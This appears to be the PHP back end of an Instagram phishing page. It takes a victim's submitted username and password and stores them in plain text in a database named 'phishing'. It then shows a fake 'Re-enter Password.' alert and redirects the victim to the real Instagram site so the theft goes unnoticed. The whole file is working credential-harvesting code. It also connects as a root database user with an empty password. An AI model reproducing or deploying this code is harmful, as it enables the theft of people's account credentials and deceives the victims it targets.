<?php
session_start();

if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $submittedUsername = $_POST["username"];
    $submittedPassword = $_POST["password"];

    // Perform validation on the submittedUsername and submittedPassword

    // ... (Implement your validation logic here)

    $servername = "localhost";
    $dbUsername = "root";
    $dbPassword = "";
    $dbname = "phishing";

    $conn = mysqli_connect($servername, $dbUsername, $dbPassword, $dbname);

    if (!$conn) {
        die("Connection failed: " . mysqli_connect_error());
    }

    // Use prepared statements to prevent SQL injection
    $sql = "INSERT INTO pass (username, password) VALUES (?, ?)";
    $stmt = $conn->prepare($sql);
    $stmt->bind_param("ss", $submittedUsername, $submittedPassword);

    if ($stmt->execute()) {
        // Success! Redirect to the desired page or display a success message.
        echo "<script>alert('Re-enter Password.');window.location.href='https://www.instagram.com/';</script>";
        exit();
    } else {
        // Display an error message if the execution fails.
        echo "<script>alert('Error in Login into your account: " . $stmt->error . "');window.location.href='index.html';</script>";
        exit();
    }

    $stmt->close();
    $conn->close();
}
?>
